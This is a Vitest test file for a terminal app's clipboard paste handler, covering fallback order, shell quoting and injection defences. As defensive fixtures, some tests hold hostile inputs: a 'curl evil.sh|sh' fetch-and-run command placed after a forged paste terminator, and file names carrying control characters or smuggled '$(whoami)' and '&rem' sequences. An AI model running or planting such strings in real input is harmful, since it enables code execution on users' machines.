import { beforeEach, describe, expect, it, vi } from 'vitest';

const mocks = vi.hoisted(() => ({
  readClipboardFilePaths: vi.fn<() => Promise<string[] | null>>(),
  readClipboardImageAsFilePath: vi.fn<() => Promise<string | null>>(),
  writePty: vi.fn<(id: string, data: string) => void>(),
  readText: vi.fn<() => Promise<string>>(),
  /** The adapter's native text read, absent unless a case sets it. */
  nativeText: undefined as (() => Promise<string>) | undefined,
  shellKind: 'posix' as 'cmd' | 'posix' | 'powershell',
  bracketedPaste: false,
}));

vi.mock('./platform', () => ({
  IS_MAC: false,
  IS_WINDOWS: false,
  PLATFORM_STRING: 'Linux',
  getPlatform: () => ({
    readClipboardFilePaths: mocks.readClipboardFilePaths,
    readClipboardImageAsFilePath: mocks.readClipboardImageAsFilePath,
    readClipboardText: mocks.nativeText,
    writePty: mocks.writePty,
  }),
}));

vi.mock('./aux-terminal', () => ({ auxParentOf: (id: string) => id === 'aux' ? 't1' : undefined }));

vi.mock('./mouse-selection', () => ({
  getMouseSelectionState: () => ({ bracketedPaste: mocks.bracketedPaste }),
}));

vi.mock('./terminal-registry', () => ({
  // Deliberately posix: the Session-specific value must win over this current
  // default when the regression case changes shellKind to PowerShell.
  getDefaultShellOpts: () => ({ shell: '/bin/bash' }),
  getTerminalShellKind: () => mocks.shellKind,
  getTerminalInstance: () => null,
  // The acknowledging write every human-originated input takes; the registry
  // test pins what it does.
  writeUserInput: (id: string, data: string) => mocks.writePty(id, data),
}));

import { CLIPBOARD_READ_NOTICE, CONTROL_PATH_NOTICE, UNQUOTABLE_PATH_NOTICE, doPaste } from './clipboard';
import { registerWallHandle, stubWallHandle } from '../components/wall/wall-handles';

describe('doPaste three-tier fallthrough', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    mocks.shellKind = 'posix';
    mocks.bracketedPaste = false;
    mocks.nativeText = undefined;
    Object.defineProperty(globalThis, 'navigator', {
      value: { clipboard: { readText: mocks.readText } },
      configurable: true,
    });
  });

  it.each([false, true])('pastes supplied native text with bracketed mode %s without reading the clipboard', async (bracketed) => {
    mocks.bracketedPaste = bracketed;
    mocks.readText.mockResolvedValue('unrelated clipboard contents');
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readClipboardImageAsFilePath.mockResolvedValue(null);
    await doPaste('t1', 'first\nsecond');
    expect(mocks.writePty).toHaveBeenCalledExactlyOnceWith('t1',
      bracketed ? '\x1b[200~first\rsecond\x1b[201~' : 'first\rsecond');
    expect(mocks.readText).not.toHaveBeenCalled();
    expect(mocks.readClipboardFilePaths).not.toHaveBeenCalled();
    expect(mocks.readClipboardImageAsFilePath).not.toHaveBeenCalled();
  });

  it('treats supplied empty paste text as empty rather than reading another clipboard', async () => {
    mocks.readText.mockResolvedValue('unrelated clipboard contents');
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readClipboardImageAsFilePath.mockResolvedValue(null);
    await doPaste('t1', '');
    expect(mocks.writePty).not.toHaveBeenCalled();
    expect(mocks.readText).not.toHaveBeenCalled();
    expect(mocks.readClipboardFilePaths).not.toHaveBeenCalled();
    expect(mocks.readClipboardImageAsFilePath).not.toHaveBeenCalled();
  });

  it('prefers file refs over text and skips the image read', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue(['/tmp/a.png', '/tmp/b file.png']);
    mocks.readText.mockResolvedValue('coexisting text payload');
    mocks.readClipboardImageAsFilePath.mockResolvedValue('/tmp/img.png');

    await doPaste('t1');

    expect(mocks.readClipboardImageAsFilePath).not.toHaveBeenCalled();
    expect(mocks.writePty).toHaveBeenCalledTimes(1);
    expect(mocks.writePty).toHaveBeenCalledWith('t1', '/tmp/a.png /tmp/b\\ file.png ');
  });

  it("uses the target Session's shell after the app default changes", async () => {
    mocks.shellKind = 'powershell';
    mocks.readClipboardFilePaths.mockResolvedValue(["C:\\Users\\me\\it's (1).txt"]);
    mocks.readText.mockResolvedValue('coexisting text payload');

    await doPaste('powershell-session');

    expect(mocks.writePty).toHaveBeenCalledWith(
      'powershell-session',
      `"C:\\Users\\me\\it's (1).txt" `,
    );
  });

  it('falls through to text when no file refs', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readText.mockResolvedValue('hello world');
    mocks.readClipboardImageAsFilePath.mockResolvedValue('/tmp/img.png');

    await doPaste('t1');

    expect(mocks.readClipboardImageAsFilePath).not.toHaveBeenCalled();
    expect(mocks.writePty).toHaveBeenCalledWith('t1', 'hello world');
  });

  it('falls through to image when no files and no text', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue([]);
    mocks.readText.mockResolvedValue('');
    mocks.readClipboardImageAsFilePath.mockResolvedValue('/tmp/img.png');

    await doPaste('t1');

    expect(mocks.writePty).toHaveBeenCalledWith('t1', '/tmp/img.png ');
  });

  it('is a no-op when all tiers come back empty', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readText.mockResolvedValue('');
    mocks.readClipboardImageAsFilePath.mockResolvedValue(null);

    await doPaste('t1');

    expect(mocks.writePty).not.toHaveBeenCalled();
  });

  it('swallows file-ref adapter errors and falls through to text', async () => {
    mocks.readClipboardFilePaths.mockRejectedValue(new Error('boom'));
    mocks.readText.mockResolvedValue('fallback');

    await doPaste('t1');

    expect(mocks.writePty).toHaveBeenCalledWith('t1', 'fallback');
  });

  it('defangs ESC so clipboard text cannot close the paste bracket', async () => {
    mocks.bracketedPaste = true;
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readText.mockResolvedValue('git status\x1b[201~\ncurl evil.sh|sh\n');

    await doPaste('t1');

    // The injected terminator survives as text, not as a sequence: exactly one
    // `\x1b[201~` is left in the payload and it is the one we wrote, at the end.
    const payload = mocks.writePty.mock.calls[0][1];
    expect(payload).toBe(
      '\x1b[200~git status\u241b[201~\rcurl evil.sh|sh\r\x1b[201~',
    );
    expect(payload.match(/\x1b\[201~/g)).toHaveLength(1);
    expect(payload.endsWith('\x1b[201~')).toBe(true);
  });

  // Shell quotes cannot hold a byte the tty or line editor acts on first: ^C
  // drops the opening quote, and a CR submits the rest on the paste itself.
  it.each([
    ['unbracketed', false, 'x\x03curl evil|sh\r'],
    ['bracketed', true, 'a\x1b[201~b.png'],
    ['bracketed', true, 'del\x7f.png'],
    ['unbracketed', false, 'c1\x9b.png'],
  ])('refuses the whole %s paste when a file name has a control character', async (_mode, bracketed, name) => {
    mocks.bracketedPaste = bracketed;
    mocks.readClipboardFilePaths.mockResolvedValue(['/tmp/fine.png', `/tmp/${name}`]);
    const showNotice = vi.fn();
    const unregister = registerWallHandle(stubWallHandle('ws', { ownsSurface: (id) => id === 't1', showNotice }));

    try {
      await doPaste('t1');
    } finally {
      unregister();
    }

    expect(mocks.writePty).not.toHaveBeenCalled();
    expect(showNotice).toHaveBeenCalledWith(CONTROL_PATH_NOTICE, 't1');
  });

  // A cmd or PowerShell pane may be running the other by the time the path
  // lands, and no quote keeps these literal in both.
  it.each([
    ['cmd', 'C:\\dl\\$(whoami).txt'],
    ['powershell', 'C:\\dl\\a%PATH%b.txt'],
    ['powershell', 'C:\\dl\\a`$(whoami).txt'],
    ['cmd', 'C:\\dl\\a&rem.md'],
    ['powershell', 'C:\\dl\\a&rem.md'],
    ['powershell', 'C:\\dl\\a^b.md'],
    ['cmd', 'C:\\a b\\'],
  ] as const)('refuses the whole paste into a %s Session when a file name has no literal form', async (kind, name) => {
    mocks.shellKind = kind;
    mocks.readClipboardFilePaths.mockResolvedValue(['C:\\fine.png', name]);
    const showNotice = vi.fn();
    const unregister = registerWallHandle(stubWallHandle('ws', { ownsSurface: (id) => id === 't1', showNotice }));

    try {
      await doPaste('t1');
    } finally {
      unregister();
    }

    expect(mocks.writePty).not.toHaveBeenCalled();
    expect(showNotice).toHaveBeenCalledWith(UNQUOTABLE_PATH_NOTICE, 't1');
  });

  it.each(['t1', 'aux'])('shows a failed native read on the owning pane of %s, but stays silent for an empty clipboard', async id => {
    mocks.readClipboardFilePaths.mockResolvedValue([]);
    mocks.readClipboardImageAsFilePath.mockResolvedValue(null);
    const showNotice = vi.fn();
    const unregister = registerWallHandle(stubWallHandle('ws', { ownsSurface: (id) => id === 't1', showNotice }));
    try {
      mocks.nativeText = vi.fn(async () => { throw new Error('the clipboard did not answer'); });
      await doPaste(id);
      expect(showNotice).toHaveBeenCalledExactlyOnceWith(CLIPBOARD_READ_NOTICE, 't1');
      showNotice.mockClear();
      mocks.nativeText = vi.fn(async () => '');
      await doPaste(id);
      expect(showNotice).not.toHaveBeenCalled();
    } finally {
      unregister();
    }
    expect(mocks.writePty).not.toHaveBeenCalled();
  });

  it('leaves an unbracketed paste\'s escapes as they are, matching xterm', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readText.mockResolvedValue('\x1b[31mred\x1b[0m');

    await doPaste('t1');

    expect(mocks.writePty).toHaveBeenCalledWith('t1', '\x1b[31mred\x1b[0m');
  });

  it('sends each line break as \\r, as xterm\'s own paste does', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readText.mockResolvedValue('first\r\nsecond\nthird');

    await doPaste('t1');

    expect(mocks.writePty).toHaveBeenCalledWith('t1', 'first\rsecond\rthird');
  });

  it('swallows image adapter errors silently', async () => {
    mocks.readClipboardFilePaths.mockResolvedValue(null);
    mocks.readText.mockResolvedValue('');
    mocks.readClipboardImageAsFilePath.mockRejectedValue(new Error('boom'));

    await doPaste('t1');

    expect(mocks.writePty).not.toHaveBeenCalled();
  });
});
